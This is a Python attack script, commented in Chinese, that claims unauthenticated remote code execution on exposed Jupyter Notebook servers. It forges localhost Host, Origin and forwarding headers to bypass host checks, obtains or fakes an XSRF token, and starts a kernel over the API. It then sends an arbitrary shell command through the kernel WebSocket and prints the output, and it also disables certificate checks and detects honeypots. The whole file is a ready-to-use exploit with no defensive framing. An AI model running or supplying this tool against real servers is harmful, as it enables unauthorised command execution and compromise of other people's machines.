#!/usr/bin/env python3
# jexec: 未授权 Jupyter Notebook RCE（含 Host 校验伪装）
# 用法: python3 jexec.py http://IP:PORT "id; hostname; nvidia-smi -L 2>/dev/null | head -3"
# 依赖: websocket-client
import sys, json, re, time, ssl, urllib.request, urllib.error

try:
    import websocket  # noqa
except ImportError:
    print("[!] need websocket-client", file=sys.stderr)
    sys.exit(2)

UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0 Safari/537.36"
ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

def http(url, path, method="GET", headers=None, data=None, timeout=15, port=None):
    m = re.match(r'https?://([^/:]+):?(\d+)?', url)
    host, real_port = m.group(1), m.group(2)
    port = port or real_port
    base = f"http://{host}:{port}" if url.startswith('http:') else f"https://{host}:{port}"
    h = {
        "User-Agent": UA,
        "Host": f"localhost:{port}",
        "X-Forwarded-Host": "localhost",
        "X-Forwarded-For": "127.0.0.1",
        "Origin": f"http://localhost:{port}",
        "Accept": "application/json, text/plain, */*",
    }
    if headers: h.update(headers)
    if data is not None:
        data = data if isinstance(data, bytes) else data.encode()
        h["Content-Type"] = "application/json"
    req = urllib.request.Request(base + path, data=data, headers=h, method=method)
    try:
        r = urllib.request.urlopen(req, timeout=timeout, context=ctx)
        return r.status, r.read().decode("utf-8", "ignore"), dict(r.headers)
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "ignore"), dict(e.headers)
    except Exception as e:
        return 0, "", {"_err": str(e)}

def main():
    if len(sys.argv) < 3:
        print(__doc__); sys.exit(1)
    url, cmd = sys.argv[1], sys.argv[2]
    port = re.match(r'https?://[^/:]+:(\d+)', url)
    port = port.group(1) if port else ("443" if url.startswith('https') else "80")

    # 1) 拿 _xsrf（页面值 + Set-Cookie 两路）
    st, body, hdr = http(url, "/login", port=port)
    m = re.search(r'name="_xsrf" value="([^"]+)"|"_xsrf"\s*:\s*"([^"]+)"', body)
    xsrf = (m.group(1) or m.group(2)) if m else None
    ck = hdr.get("set-cookie", hdr.get("Set-Cookie", ""))
    mc = re.search(r'_xsrf=([^;,\s]+)', ck)
    if mc and not xsrf:
        xsrf = mc.group(1)
    if not xsrf:
        xsrf = "2|" + "x" * 32
    print(f"[*] /login HTTP {st}, xsrf cookie={'yes' if mc else 'no'}", flush=True)

    # 2) 建 kernel（带 cookie，否则 403 XSRF mismatch）
    cookie_hdr = f"_xsrf={xsrf}"
    st, body, hdr = http(url, "/api/kernels", method="POST", port=port,
                         headers={"X-XSRFToken": xsrf, "Cookie": cookie_hdr,
                                  "Referer": f"http://localhost:{port}/tree"},
                         data=json.dumps({"name": "python3"}))
    print(f"[*] POST /api/kernels HTTP {st}: {body[:120]}", flush=True)
    kid = None
    try:
        kid = json.loads(body).get("id")
    except Exception:
        pass
    if not kid:
        print("[!] no kernel id (token-protected or honeypot)"); sys.exit(1)
    print(f"[+] kernel id = {kid}", flush=True)

    # 3) WebSocket：连真实 IP，只伪装 Host/Origin（连 localhost 会打回本机！）
    m2 = re.match(r'https?://([^/:]+)', url)
    ws_host = m2.group(1)
    ws_url = f"ws{'s' if url.startswith('https') else ''}://{ws_host}:{port}/api/kernels/{kid}/channels?session_id={kid}"
    from websocket import create_connection
    ws = create_connection(ws_url, header=[
        f"Host: localhost:{port}", f"Origin: http://localhost:{port}", f"User-Agent: {UA}",
        f"X-Forwarded-Host: localhost", f"X-Forwarded-For: 127.0.0.1", f"Cookie: _xsrf={xsrf}",
    ], sslopt={"cert_reqs": ssl.CERT_NONE}, timeout=20)
    print("[+] WS connected", flush=True)

    code = f"""
import subprocess
r = subprocess.run('{cmd}', shell=True, capture_output=True, text=True, timeout=60)
print('===OUT_START===')
print(r.stdout)
print(r.stderr, end='')
print('===OUT_END===')
"""
    ws.send(json.dumps({
        "header": {"msg_id": "x1", "username": "", "session": kid,
                   "msg_type": "execute_request", "version": "5.3"},
        "parent_header": {}, "metadata": {},
        "content": {"code": code, "silent": False, "store_history": False,
                    "user_expressions": {}, "allow_stdin": False},
        "buffers": [], "channel": "shell"}))
    got = ""
    t0 = time.time()
    while time.time() - t0 < 90:
        try:
            msg = ws.recv()
        except Exception as e:
            print(f"[!] WS recv: {e}"); break
        m = json.loads(msg)
        if m.get("channel") == "shell" and m.get("parent_header", {}).get("msg_id") == "x1":
            got += m.get("content", {}).get("text", "")
            if m.get("content", {}).get("execution_state") == "idle":
                break
        if m.get("channel") == "iopub":
            c = m.get("content", {})
            got += c.get("text", "") or "".join(c.get("traceback", []))
    ws.close()
    got = re.sub(r'\x1b\[[0-9;]*m', '', got)
    m = re.search(r'===OUT_START===(.*)===OUT_END===', got, re.S)
    if m:
        print(m.group(1).strip())
    else:
        print("[raw]", got[:2000])

if __name__ == "__main__":
    main()
